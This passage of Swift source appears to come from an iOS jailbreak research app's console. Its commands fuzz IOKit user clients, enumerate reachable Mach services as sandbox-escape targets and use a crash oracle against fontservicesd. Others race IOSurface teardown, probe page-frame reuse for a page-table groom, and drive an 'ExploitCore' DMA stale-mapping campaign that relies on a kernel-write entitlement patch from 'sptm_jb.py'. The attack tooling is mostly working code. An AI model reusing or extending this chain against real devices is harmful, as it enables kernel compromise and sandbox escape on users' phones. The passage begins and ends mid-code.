            #include <metal_stdlib>
            using namespace metal;
            template<int N> struct R { static constant int v = R<N-1>::v + 1; };
            template<> struct R<0> { static constant int v = 0; };
            kernel void k(device int *o [[buffer(0)]]) { o[0] = R<20000>::v; }
            """
        case "macro":
            // Recursive macro expansion depth.
            text = (0..<2000).map { "#define M\($0) M\($0 + 1)" }.joined(separator: "\n")
                 + "\nkernel void k(device int *o [[buffer(0)]]) { o[0] = M0; }\n"
        default:
            text = """
            #include <metal_stdlib>
            using namespace metal;
            kernel void add(device float *a [[buffer(0)]],
                            device float *b [[buffer(1)]],
                            uint i [[thread_position_in_grid]]) {
                a[i] = a[i] + b[i];
            }
            """
        }
        return MetalFuzz.shader(text, label: mode).joined(separator: "\n") + "\n"
    }

    // MARK: - fontprobe (in-process oracle against com.apple.fontservicesd)
    //
    // The userspace entry point. Font parsing happens INSIDE fontservicesd, not
    // in this process, so a memory bug there is code execution in a daemon that
    // our sandbox could not otherwise reach — unlike feeding a malformed image
    // to ImageIO, which only kills us.
    //
    // Crash oracle: Mach port names are TASK-LOCAL, so comparing the port across
    // app launches is meaningless (measured: the same service gave 0x5c1b and
    // 0x611b with the daemon untouched). Inside ONE process it is valid: look up
    // fontservicesd, hand it a font, look it up again. If the daemon died its
    // held send right becomes a dead name and the second lookup differs.
    //
    // Control first: register a VALID font and require that the port does not
    // move and the call succeeds. Only then is a mutation result meaningful.
    private func cmdFontProbe(args: [String]) -> String {
        guard let lib = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY) else {
            return "fontprobe: dlopen failed\n"
        }
        defer { dlclose(lib) }
        typealias GetPort = @convention(c) (UInt32, Int32, UnsafeMutablePointer<UInt32>?) -> Int32
        typealias Lookup = @convention(c) (UInt32, UnsafePointer<CChar>,
                                           UnsafeMutablePointer<UInt32>?, Int32, UInt64) -> Int32
        typealias Dealloc = @convention(c) (UInt32, UInt32) -> Int32
        guard let fTask = dlsym(lib, "mach_task_self_"),
              let fGet = dlsym(lib, "task_get_special_port"),
              let fLook = dlsym(lib, "bootstrap_look_up2"),
              let fDealloc = dlsym(lib, "mach_port_deallocate") else {
            return "fontprobe: dlsym failed\n"
        }
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        let getPort = unsafeBitCast(fGet, to: GetPort.self)
        let look = unsafeBitCast(fLook, to: Lookup.self)
        let dealloc = unsafeBitCast(fDealloc, to: Dealloc.self)

        var bp: UInt32 = 0
        _ = getPort(task, 4, &bp)
        let svc = "com.apple.fontservicesd"
        func fontPort() -> UInt32 {
            var p: UInt32 = 0
            _ = svc.withCString { look(bp, $0, &p, 0, 0) }
            return p
        }

        let before = fontPort()
        var lines = ["fontprobe: fontservicesd port before = 0x\(String(before, radix: 16))"]

        // Source font. Default is a real system font so the control is genuine.
        let src = args.first ?? "/System/Library/Fonts/Core/TimesNewRoman.ttf"
        guard let data = try? Data(contentsOf: URL(fileURLWithPath: src)), !data.isEmpty else {
            lines.append("  cannot read \(src) — no control possible")
            if before != 0 { _ = dealloc(task, before) }
            return lines.joined(separator: "\n") + "\n"
        }
        let dst = NSTemporaryDirectory() + "probe_\(data.count).ttf"
        try? data.write(to: URL(fileURLWithPath: dst))
        lines.append("  source: \(src) (\(data.count) bytes, "
                     + "sha \(Core.contentClass(data)))")

        var err: Unmanaged<CFError>?
        // Scope matters: .user was measured to fail with 307 (NotAuthorized),
        // so try each and report which is even permitted before drawing any
        // conclusion about the daemon.
        let scopeName = args.count > 1 ? args[1] : "process"
        let scope: CTFontManagerScope = scopeName == "user" ? .user
            : scopeName == "persistent" ? .persistent : .process
        let ok = CTFontManagerRegisterFontsForURL(URL(fileURLWithPath: dst) as CFURL,
                                                  scope, &err)
        lines.append("  register(.\(scopeName)) -> \(ok ? "true" : "false")")
        if let e = err?.takeRetainedValue() {
            lines.append("  error: \(e)")
        }

        let after = fontPort()
        lines.append("  fontservicesd port after  = 0x\(String(after, radix: 16))")
        if before != 0 && after != 0 && before == after {
            lines.append("  ORACLE: port unchanged — daemon alive after parsing")
        } else if before != 0 && after != before {
            lines.append("  ORACLE: **PORT CHANGED** — daemon restarted (it died)")
        } else {
            lines.append("  ORACLE: inconclusive (port unavailable before or after)")
        }
        if before != 0 { _ = dealloc(task, before) }
        if after != 0 && after != before { _ = dealloc(task, after) }
        try? FileManager.default.removeItem(atPath: dst)
        return lines.joined(separator: "\n") + "\n"
    }


    //
    // The IOKit map answered "which kernel user clients can I open". This answers
    // the userspace equivalent: "which Mach services can I send a message to".
    // That is where a sandbox escape starts — a daemon that trusts app-supplied
    // data. `bootstrap_look_up2` returning KERN_SUCCESS means the service is
    // reachable and worth feeding malformed input.
    //
    // Names are looked up one at a time; a failure is BOOTSTRAP_UNKNOWN_SERVICE
    // (3, not present / not in this sandbox's allow-list) or a sandbox denial
    // (1102/other). Only success matters here.
    private func cmdSvcLookup(args: [String]) -> String {
        var names = args
        if names.isEmpty {
            names = ["com.apple.mediaserverd", "com.apple.audio.coreaudiod",
                     "com.apple.audio.audiohald", "com.apple.backboardd",
                     "com.apple.SpringBoard", "com.apple.frontboard.systemappservices",
                     "com.apple.runningboardd", "com.apple.windowserver",
                     "com.apple.system.logger", "com.apple.system.notification_center",
                     "com.apple.distributed_notifications", "com.apple.cfprefsd",
                     "com.apple.securityd", "com.apple.powerd",
                     "com.apple.iohideventsystem", "com.apple.IOAccelerator",
                     "com.apple.networkd", "com.apple.mDNSResponder",
                     "com.apple.NSURLSession-work", "com.apple.WebKit.Networking",
                     "com.apple.corereportd", "com.apple.diagnosticd",
                     "com.apple.locationd", "com.apple.contactsd",
                     "com.apple.imagent", "com.apple.identityservicesd",
                     "com.apple.telephonyutilities.callservicesd",
                     "com.apple.accessibility.axAuditDaemon",
                     "com.apple.fontservicesd", "com.apple.TextInput.kbd",
                     "com.apple.SystemConfiguration", "com.apple.airplay",
                     "com.apple.symptom_diagnostics", "com.apple.analyticsd",
                     "com.apple.PerfPowerServices", "com.apple.MobileGestalt"]
        }
        guard let lib = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY) else {
            return "svclookup: dlopen libSystem failed\n"
        }
        defer { dlclose(lib) }
        typealias GetPort = @convention(c) (UInt32, Int32,
                                            UnsafeMutablePointer<UInt32>?) -> Int32
        typealias Lookup = @convention(c) (UInt32, UnsafePointer<CChar>,
                                           UnsafeMutablePointer<UInt32>?,
                                           Int32, UInt64) -> Int32
        guard let fTask = dlsym(lib, "mach_task_self_"),
              let fGet = dlsym(lib, "task_get_special_port"),
              let fLook = dlsym(lib, "bootstrap_look_up2"),
              let fDealloc = dlsym(lib, "mach_port_deallocate") else {
            return "svclookup: dlsym failed (bootstrap_look_up2 missing)\n"
        }
        typealias Dealloc = @convention(c) (UInt32, UInt32) -> Int32
        let dealloc = unsafeBitCast(fDealloc, to: Dealloc.self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        let getPort = unsafeBitCast(fGet, to: GetPort.self)
        let look = unsafeBitCast(fLook, to: Lookup.self)
        let TASK_BOOTSTRAP_PORT: Int32 = 4
        var bp: UInt32 = 0
        let gp = getPort(task, TASK_BOOTSTRAP_PORT, &bp)
        var lines = ["svclookup: bootstrap port 0x\(String(bp, radix: 16)) "
                     + "(task_get_special_port=0x\(String(UInt32(bitPattern: gp), radix: 16)))",
                     "  \(names.count) name(s) tried"]
        var reachable: [String] = []
        for n in names {
            var port: UInt32 = 0
            let kr = n.withCString { look(bp, $0, &port, 0, 0) }
            if kr == 0 && port != 0 {
                reachable.append(n)
                lines.append("  REACHABLE  \(n)  port 0x\(String(port, radix: 16))")
                // Release the send right: leaking one per name per call adds up
                // over a campaign and was pointless resource churn.
                _ = dealloc(task, port)
            }
        }
        lines.append("  reachable: \(reachable.count)/\(names.count)")
        return lines.joined(separator: "\n") + "\n"
    }


    private func cmdAGXFuzz(args: [String]) -> String {
        let secs = Double(args.first ?? "30") ?? 30
        let seed: UInt64 = args.count > 1 ? (UInt64(args[1], radix: 16) ?? 0xA6F0) : 0xA6F0
        return MetalFuzz.AGXFuzz.run(seconds: secs, seed: seed).joined(separator: "\n") + "\n"
    }

    // MARK: - metalblit (time ONE blit at chosen offsets)
    private func cmdMetalBlit(args: [String]) -> String {
        func num(_ i: Int, _ d: Int) -> Int {
            guard args.count > i, let v = Int(args[i]) else { return d }
            return v
        }
        return MetalFuzz.blit(off: num(0, 0), doff: num(1, 0), len: num(2, 1))
            .joined(separator: "\n") + "\n"
    }

    // MARK: - fuzzsvc (in-app selector fuzzer — removes the host round-trip)
    //
    // Why in-app. Driving fuzzing from the host means one SSH command per call,
    // and a piped session of ~48 commands hangs the shell thread (measured twice
    // here), so every sweep had to be chunked and restarted. Running the loop
    // inside a single command removes both limits: thousands of calls per
    // invocation, no long-lived session to hang, and one compact digest that
    // always fits a single read.
    //
    // It opens each service ONCE and sweeps selector × shape in-process. Results
    // are filtered to "anything that is not kIOReturnBadArgument", because
    // BadArgument is the dispatcher rejecting our declared shape — everything
    // else means execution got further.
    private func cmdFuzzSvc(args: [String]) -> String {
        let seconds = Double(args.first ?? "5") ?? 5
        let services = args.count > 1 ? Array(args.dropFirst())
                                      : ["IOSurfaceRoot", "IOMobileFramebuffer",
                                         "AppleJPEGDriver", "AGXAccelerator"]
        let maxSel = 48
        let shapes: [(Int, Int)] = [(0, 0), (1, 0), (2, 0), (4, 0),
                                    (0, 8), (0, 16), (0, 24), (0, 64)]

        var lines = ["fuzzsvc: \(services.count) service(s), \(seconds)s budget, "
                     + "selectors 0..<\(maxSel), \(shapes.count) shapes"]
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                               RTLD_LAZY) else {
            return "fuzzsvc: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "fuzzsvc: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        let deadline = Date().addingTimeInterval(seconds)
        var totalCalls = 0

        for name in services {
            guard let dict = ioMatch(name) else { continue }
            let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
            if svc == 0 { lines.append("  \(name): not present"); continue }
            // try a few open types; keep the first that succeeds
            var conn: UInt32 = 0
            var usedType: UInt32 = 0
            var opened = false
            for t: UInt32 in 0...3 {
                conn = 0
                if ioOpen(svc, task, t, &conn) == 0 && conn != 0 {
                    usedType = t; opened = true; break
                }
            }
            if !opened { lines.append("  \(name): cannot open (t0..t3)"); continue }

            var hits: [(Int, Int, Int, UInt32)] = []
            outer: for sel in 0..<maxSel {
                for (si, st) in shapes {
                    if Date() > deadline { break outer }
                    var input = [UInt64](repeating: 0, count: max(si, 1))
                    var sIn = [UInt8](repeating: 0, count: max(st, 1))
                    var sOut = [UInt8](repeating: 0, count: 64)
                    var out = [UInt64](repeating: 0, count: 1)
                    var soCnt: UInt32 = 0
                    var stoCnt = 0
                    let kr = sIn.withUnsafeBytes { src -> Int32 in
                        sOut.withUnsafeMutableBytes { dst -> Int32 in
                            call(conn, UInt32(sel), input, UInt32(si),
                                 src.baseAddress!, st, &out, &soCnt,
                                 dst.baseAddress!, &stoCnt)
                        }
                    }
                    totalCalls += 1
                    let code = UInt32(bitPattern: kr)
                    if code != 0xe00002c2 {
                        hits.append((sel, si, st, code))
                    }
                }
            }
            _ = ioClose(conn)
            lines.append("  \(name): type \(usedType), \(hits.count) non-BadArgument")
            for (sel, si, st, code) in hits.prefix(24) {
                lines.append(String(format: "     sel %-3d si=%-2d st=%-3d -> 0x%08x",
                                    sel, si, st, code))
            }
        }
        lines.append("  total calls: \(totalCalls)")
        return lines.joined(separator: "\n") + "\n"
    }


    private func cmdMetalFuzz(args: [String]) -> String {
        let n = max(Int(args.first ?? "2000") ?? 2000, 1)
        return MetalFuzz.run(iterations: n).joined(separator: "\n") + "\n"
    }

    // MARK: - iosrace (public-API race on the IOSurface lookup/teardown path)
    //
    // Why this and not more selector fuzzing. The 27.2 fix adds a not-ready gate
    // to a keyed list lookup and marks nodes not-ready during teardown; in 27.0.1
    // nothing stops a lookup from handing out a node that is being destroyed.
    // Both sides are reachable through the PUBLIC IOSurface API, which is
    // sanctioned, unentitled, and does not depend on any dispatch table being
    // decoded — so this exercises the same kernel code the fix protects.
    //
    // Shape: creator threads churn IOSurfaces (create → drop, so each iteration
    // destroys one), while lookup threads hammer IOSurfaceLookup on the most
    // recently published ID. A hit is a panic or corruption on a dev unit.
    private func cmdIOSRace(args: [String]) -> String {
        let workers = max(Int(args.first ?? "4") ?? 4, 2)
        let seconds = Double(args.dropFirst().first ?? "6") ?? 6
        var lines = ["iosrace: \(workers) workers for \(seconds)s "
                     + "(IOSurfaceCreate/drop vs IOSurfaceLookup)"]
        let deadline = Date().addingTimeInterval(seconds)
        let lock = NSLock()
        var published: UInt32 = 0
        var created = 0
        var looked = 0
        var lookMiss = 0
        let props: [CFString: Any] = [
            kIOSurfaceWidth: 128,
            kIOSurfaceHeight: 128,
            kIOSurfaceBytesPerElement: 4,
            kIOSurfacePixelFormat: 0x42475241,   // 'BGRA'
        ]

        DispatchQueue.concurrentPerform(iterations: workers) { i in
            var localCreated = 0, localLooked = 0, localMiss = 0
            let isLookup = (i % 2 == 1)
            while Date() < deadline {
                if isLookup {
                    lock.lock(); let id = published; lock.unlock()
                    if id != 0 {
                        localLooked += 1
                        if IOSurfaceLookup(id) == nil { localMiss += 1 }
                    }
                } else {
                    // Create and immediately drop: ARC releases at scope exit,
                    // which is what drives the teardown path.
                    if let surf = IOSurfaceCreate(props as CFDictionary) {
                        let id = IOSurfaceGetID(surf)
                        lock.lock(); published = id; lock.unlock()
                        localCreated += 1
                        _ = IOSurfaceGetBaseAddress(surf)
                    }
                }
            }
            lock.lock()
            created += localCreated; looked += localLooked; lookMiss += localMiss
            lock.unlock()
        }
        lines.append("  created+dropped: \(created)")
        lines.append("  lookups: \(looked)  (misses \(lookMiss) — misses are expected"
                     + " once a surface is torn down)")
        lines.append("  survived: no panic. The race did not fire in this window;")
        lines.append("  it proves nothing either way, and is safe to repeat.")
        return lines.joined(separator: "\n") + "\n"
    }


    // Drives the §6 campaign with JPEGDmaClient: real s1 submissions through
    // the AppleJPEGDriver user client, whose source and destination frames are
    // OUR mmap'd pages, so the §4B reclaim happens underneath a mapping the
    // driver took while the frame was still live — the ordering `bgrace` below
    // lacked (it reclaimed a page the driver had never been shown, so no stale
    // mapping could exist to observe).
    //
    // Requires stage C's JPEG entitlement patch (the s8 gate bit at
    // [uc+0x108]): without it the preflight fails on s8 = 0xe00002bc and this
    // command says so instead of running a campaign that cannot form the
    // condition.
    //
    // This route's readout is an encoded bitstream, not page-table bytes, so
    // the campaign's `hits` stay 0 here BY CONSTRUCTION — a hit would require a
    // structured PTE readback, which this client cannot produce. The §4B signal
    // on this route is the destination content-class comparison (staleRead vs
    // re-prepared), printed below.
    private func cmdJRace(args: [String]) -> String {
        let iterations = args.first.flatMap { Int($0) } ?? 6
        let rounds = args.dropFirst().first.flatMap { Int($0) } ?? 2
        let modes = ["unmap", "dontneed", "freereusable", "pressure", "dontneed-dst"]
        var mode = args.dropFirst(2).first ?? "unmap"
        if !modes.contains(mode) { mode = "unmap" }
        var lines = ["jrace — §4B/§4E JPEG campaign (iterations \(iterations), " +
                     "rounds \(rounds), mode \(mode))"]
        let client = JPEGDmaClient()
        client.formationMode = mode
        do {
            try client.preflight()
        } catch {
            lines.append("  preflight failed: \(error)")
            lines.append("  → the JPEG encoder session never came up. Run stage C " +
                         "(`python3 sptm_jb.py --stage C`) to apply the 4-kwrite32")
            lines.append("    entitlement patch, then re-run. No campaign was attempted.")
            return lines.joined(separator: "\n") + "\n"
        }
        lines.append("  §4A: IOServiceOpen + s8 session start OK — real JPEG DMA submission path")
        let t0 = Date()
        do {
            let core = ExploitCore(client: client)
            let (out, _) = try core.campaign(iterations: iterations, rounds: rounds)
            lines.append(contentsOf: out.map { "  " + $0 })
        } catch {
            lines.append("  core failed: \(error)")
        }
        lines.append("  §4B release observed: staleRead \(client.staleReadTrials), " +
                     "re-prepared \(client.rePreparedTrials), " +
                     "releaseNoop \(client.releaseNoopTrials)")
        lines.append(client.staleReadTrials > 0
            ? "  ⚡ staleRead > 0 — the device read a frame it no longer owned: " +
              "THE §4B CONDITION FORMED [O]"
            : "  no stale read observed: every fire saw either a re-prepared mapping " +
              "or a release that never happened")
        lines.append("  §4E: dstWrite trials \(client.destWriteTrials) — a tolerated write is a " +
                     "miss; a write into a retyped/protected frame panics (that panic is the hit)")
        if let f = client.formationLog.first { lines.append("  formation[0]: \(f)") }
        for code in Set(client.submitCodes).sorted() {
            let n = client.submitCodes.filter { $0 == code }.count
            lines.append("  submit code \(JPEGUserClient.describe(code)) ×\(n)")
        }
        lines.append(String(format: "  wall: %.1fs", Date().timeIntervalSince(t0)))
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - madvprobe command (§4B reclaim-primitive matrix)
    // Whether an madvise primitive actually RETURNS a physical frame while the
    // VA stays valid is the precondition for the whole §4B stale-mapping
    // condition, and it is build-specific. This measures each candidate on the
    // device against a control, instead of assuming:
    //
    //   own   — after the primitive, does OUR VA still read the canary?
    //           (INTACT = the frame was never released)
    //   reuse — do any of N freshly mmap'd pages contain the canary? A fresh
    //           anonymous mapping is zero-filled, so the canary can only appear
    //           there if the frame was really returned to the free list and
    //           handed straight back out.
    //
    // A primitive showing own=wiped, reuse=0 has merely zeroed the VA (e.g.
    // re-faulted onto the shared zero page). That is NOT a frame release, and
    // building the §4B groom on it produces exactly the "contents survived /
    // nothing was reclaimed" observations this lab kept hitting.
    private func cmdMadvProbe(args: [String]) -> String {
        let page = Int(vm_page_size)
        let arenas = args.first.flatMap { Int($0) } ?? 256

        struct Probe {
            let name: String
            let dropsVA: Bool
            let run: (UnsafeMutableRawPointer, Int) -> Void
        }
        let probes: [Probe] = [
            Probe(name: "control-none", dropsVA: false, run: { _, _ in }),
            Probe(name: "DONTNEED(4)", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 4) }),
            Probe(name: "FREE(5)", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 5) }),
            Probe(name: "FREE_REUSABLE(7)", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 7) }),
            Probe(name: "REUSABLE(7)+REUSE(8)", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 7); _ = Darwin.madvise(p, n, 8) }),
            Probe(name: "REUSE(8)-alone", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 8) }),
            Probe(name: "PAGEOUT(10)", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 10) }),
            Probe(name: "ZERO(11)", dropsVA: false,
                  run: { p, n in _ = Darwin.madvise(p, n, 11) }),
            Probe(name: "munmap(control)", dropsVA: true, run: { _, _ in }),
        ]

        var lines = ["madvprobe — §4B reclaim-primitive matrix " +
                     "(page=\(page), scan=\(arenas) fresh pages)"]
        lines.append("  own=INTACT → the frame was never released · reuse>0 → " +
                     "the frame really came back to the free list")
        for (idx, probe) in probes.enumerated() {
            guard let base = mmap(nil, page, PROT_READ | PROT_WRITE,
                                  MAP_ANON | MAP_PRIVATE, -1, 0),
                  Int(bitPattern: base) != -1 else {
                lines.append("  \(probe.name): mmap failed errno=\(errno)")
                continue
            }
            var needle = [UInt8](Core.canaryPrefix)
            needle += [0x4D, 0x50, UInt8(idx), 0x00]      // 16 unique bytes
            let blocks = page / needle.count
            let b = base.assumingMemoryBound(to: UInt8.self)
            for i in 0..<blocks {
                for j in 0..<needle.count { b[i * needle.count + j] = needle[j] }
            }

            probe.run(base, page)

            var ownText = "<VA dropped>"
            if !probe.dropsVA {
                let same = (0..<needle.count).allSatisfy { b[$0] == needle[$0] }
                ownText = same ? "INTACT" : String(format: "wiped(0x%02x)", b[0])
            }

            var reuse = 0
            if let arena = mmap(nil, arenas * page, PROT_READ | PROT_WRITE,
                                MAP_ANON | MAP_PRIVATE, -1, 0),
               Int(bitPattern: arena) != -1 {
                needle.withUnsafeBytes { nb in
                    for i in 0..<arenas {
                        if memmem(arena + i * page, page, nb.baseAddress!, needle.count) != nil {
                            reuse += 1
                        }
                    }
                }
                munmap(arena, arenas * page)
            }
            munmap(base, page)
            lines.append("  \(probe.name): own=\(ownText) reuse=\(reuse)/\(arenas)")
        }
        lines.append("  verdict: a primitive that reports own=wiped AND reuse=0 " +
                     "only zeroed the VA — do not build the §4B groom on it")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - tracetail command
    // The race trace is the crash-surviving record (fsynced per line), and a
    // full `cat` over the channel gets truncated on long sessions. This prints
    // only the tail, which is what post-crash inspection needs.
    private func cmdTraceTail(args: [String]) -> String {
        let n = args.first.flatMap { Int($0) } ?? 30
        guard let text = try? String(contentsOfFile: RaceTrace.path(), encoding: .utf8) else {
            return "tracetail: no trace at \(RaceTrace.path())\n"
        }
        let lines = text.split(separator: "\n", omittingEmptySubsequences: false)
        return "tracetail — last \(min(n, lines.count)) of \(lines.count) line(s) in " +
               "\(RaceTrace.path())\n" +
               lines.suffix(n).joined(separator: "\n") + "\n"
    }

    // MARK: - reuseprobe command (§4B recycling-depth measurement)
    // The §4B condition needs a released frame to be RE-DRAWN by the allocator
    // and become a page-table page before the device fires. Whether that is
    // even reachable depends on where a freed frame sits in the free list:
    // hand it out immediately and the existing design is nearly right; hand it
    // out only after tens of thousands of allocations and no amount of spraying
    // at the old width will ever reach it.
    //
    // This measures the depth directly. Release N canary-filled frames, then
    // fault in pages one at a time and look for the canary in each: the first
    // index at which it appears is the recycling depth for that width.
    //
    // reuseprobe [FREE_PAGES] [SCAN_PAGES]
    private func cmdReuseProbe(args: [String]) -> String {
        let page = Int(vm_page_size)
        let freePages = args.first.flatMap { Int($0) } ?? 16
        let scanPages = args.dropFirst().first.flatMap { Int($0) } ?? 16384
        var lines = ["reuseprobe — §4B recycling depth " +
                     "(released=\(freePages) frame(s), scan=\(scanPages) frame(s))"]
        guard freePages > 0, scanPages > 0 else {
            return lines.joined(separator: "\n") + "\n  bad args\n"
        }
        var needle = [UInt8](Core.canaryPrefix)      // 12 bytes
        needle += [0x52, 0x50, UInt8(freePages & 0xFF), 0x00]
        let freeBytes = freePages * page
        guard let src = mmap(nil, freeBytes, PROT_READ | PROT_WRITE,
                             MAP_ANON | MAP_PRIVATE, -1, 0),
              Int(bitPattern: src) != -1 else {
            return lines.joined(separator: "\n") + "\n  candidate mmap failed\n"
        }
        let blocks = freeBytes / needle.count
        var fill = [UInt8]()
        fill.reserveCapacity(blocks * needle.count)
        for _ in 0..<blocks { fill += needle }
        fill.withUnsafeBytes { _ = memcpy(src, $0.baseAddress!, fill.count) }
        munmap(src, freeBytes)
        lines.append("  released \(freeBytes / 1024) KB of canary-filled frames " +
                     "(\(blocks) copy of the needle per frame)")

        let scanBytes = scanPages * page
        guard let dst = mmap(nil, scanBytes, PROT_READ | PROT_WRITE,
                             MAP_ANON | MAP_PRIVATE | MAP_NORESERVE, -1, 0),
              Int(bitPattern: dst) != -1 else {
            return lines.joined(separator: "\n") + "\n  scan mmap failed (errno \(errno))\n"
        }
        defer { munmap(dst, scanBytes) }

        var firstHit = -1
        var hits = 0
        var touched = 0
        let tallies = 8
        var perSlab = [Int](repeating: 0, count: tallies)
        let slab = max(scanPages / tallies, 1)
        needle.withUnsafeBytes { nb in
            for i in 0..<scanPages {
                let p = dst + i * page
                memset(p, 0x11, 1)          // fault this page in → a frame is drawn
                touched += 1
                if memmem(p, page, nb.baseAddress!, needle.count) != nil {
                    if firstHit < 0 { firstHit = i }
                    hits += 1
                    perSlab[min(i / slab, tallies - 1)] += 1
                }
            }
        }
        lines.append("  scanned \(touched) freshly faulted frame(s) = " +
                     "\(touched * page / 1024) KB consumed")
        if firstHit >= 0 {
            lines.append("  FIRST recycled at allocation index \(firstHit) " +
                         "(≈\(firstHit * page / 1024) KB of allocations)")
            lines.append("  total recycled frames: \(hits)/\(touched)")
            lines.append("  distribution by slab: " +
                         perSlab.map(String.init).joined(separator: "/"))
            lines.append("  → depth \(firstHit): the churn must consume at least " +
                         "that many frames before our frame is drawn")
        } else {
            lines.append("  canary NOT seen within \(touched) faulted frame(s) — " +
                         "INCONCLUSIVE, not a negative:")
            lines.append("  XNU zero-fills anonymous pages when it hands a frame to a new anon")
            lines.append("  mapping, so a reused frame reads as ZERO and the canary cannot")
            lines.append("  survive the reuse this probe is looking for. A canary hit therefore")
            lines.append("  proves reuse, but a miss proves nothing about depth.")
            lines.append("  SOUND reuse signal for anon frames: STRUCTURED (PTE-shaped, non-zero)")
            lines.append("  content, since page-table pages are not zero-filled — which is what")
            lines.append("  the campaign's per-page §4D scan measures, not this command.")
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - selftest (in-app console bridge health check)
    //
    // Every case below is routed through `consoleOutput(_:)` — the exact entry
    // point the app's Console tab uses — so a passing run proves the bridge
    // works for each command, not merely that the command exists. Only
    // read-only or explicitly bounded diagnostics are included: nothing here
    // can panic the device, mutate kernel state, or leave anything behind, so
    // it is safe to fire from a button or from CI.
    private func cmdSelfTest() -> String {
        struct Case {
            let name: String
            let cmd: String
            let want: String     // "" = non-empty output is enough
        }
        let cases: [Case] = [
            Case(name: "help",       cmd: "help",                 want: "built-in commands"),
            Case(name: "id",         cmd: "id",                   want: "uid="),
            Case(name: "uid0",       cmd: "uid0",                 want: "uid"),
            Case(name: "uname",      cmd: "uname -a",             want: "Darwin"),
            Case(name: "pwd",        cmd: "pwd",                  want: ""),
            Case(name: "ls",         cmd: "ls",                   want: ""),
            Case(name: "ent",        cmd: "ent",                  want: ""),
            Case(name: "ps",         cmd: "ps",                   want: ""),
            Case(name: "sysctl",     cmd: "sysctl kern.osversion", want: ""),
            Case(name: "probe",      cmd: "probe",                want: ""),
            Case(name: "jpeg",       cmd: "jpeg",                 want: "IOServiceOpen"),
            Case(name: "madvprobe",  cmd: "madvprobe 32",         want: "DONTNEED"),
            Case(name: "reuseprobe", cmd: "reuseprobe 2 256",     want: "scanned"),
            Case(name: "tracetail",  cmd: "tracetail 3",          want: ""),
        ]
        var lines = ["selftest — in-app console bridge, \(cases.count) case(s)"]
        var passed = 0
        var failures: [String] = []
        for c in cases {
            let out = consoleOutput(c.cmd)
            let ok = !out.isEmpty && (c.want.isEmpty || out.contains(c.want))
            if ok {
                passed += 1
            } else {
                let head = out.split(separator: "\n").first.map(String.init) ?? "(no output)"
                failures.append("\(c.name): \(head)")
            }
            let pad = String(repeating: " ", count: max(0, 10 - c.name.count))
            lines.append("  \(ok ? "PASS" : "FAIL")  \(c.name)\(pad) \(out.count) byte(s)")
        }
        lines.append("  \(passed)/\(cases.count) passed — bridge " +
                     (passed == cases.count ? "OK" : "DEGRADED"))
        for f in failures { lines.append("    ↳ \(f)") }
        return lines.joined(separator: "\n") + "\n"
    }

    private func cmdSysctl(args: [String]) -> String {
        guard let name = args.first else { return "sysctl: missing name\n" }
        var size = 0
        guard sysctlbyname(name, nil, &size, nil, 0) == 0, size > 0 else {
            return "sysctl: \(name): unknown oid (errno \(errno))\n"
        }
        var buf = [UInt8](repeating: 0, count: size)
        guard sysctlbyname(name, &buf, &size, nil, 0) == 0 else {
            return "sysctl: \(name): read failed (errno \(errno))\n"
        }
        let bytes = buf.prefix(size).filter { $0 != 0 }
        if bytes.allSatisfy({ $0 >= 0x20 && $0 < 0x7F }) {
            return "\(name): \(String(decoding: bytes, as: UTF8.self))\n"
        }
        if bytes.count <= 8 {
            var v: UInt64 = 0
            withUnsafeMutableBytes(of: &v) { dst in
                bytes.withUnsafeBufferPointer { src in
                    dst.copyMemory(from: UnsafeRawBufferPointer(src))
                }
            }
            return "\(name): \(v)\n"
        }
        return name + ": " + cstr(buf) + "\n"
    }

    // MARK: small helpers

    private func resolve(_ path: String) -> String {
        if path.hasPrefix("/") { return path }
        return cwd + "/" + path
    }

    private func pwName(_ uid: uid_t) -> String {
        guard let pw = getpwuid(uid), let n = pw.pointee.pw_name else { return String(uid) }
        return String(cString: n)
    }

    private func pwDir() -> String {
        if let pw = getpwuid(getuid()), let d = pw.pointee.pw_dir {
            return String(cString: d)
        }
        return cwd
    }

    private func grName(_ gid: gid_t) -> String {
        guard let gr = getgrgid(gid), let n = gr.pointee.gr_name else { return String(gid) }
        return String(cString: n)
    }

    /// C string out of a fixed char array / tuple, NUL-terminated or not.
    private func cstr<T>(_ value: T) -> String {
        var v = value
        return withUnsafeBytes(of: &v) { raw in
            var bytes: [CChar] = []
            for b in raw {
                if b == 0 { break }
                bytes.append(CChar(bitPattern: b))
            }
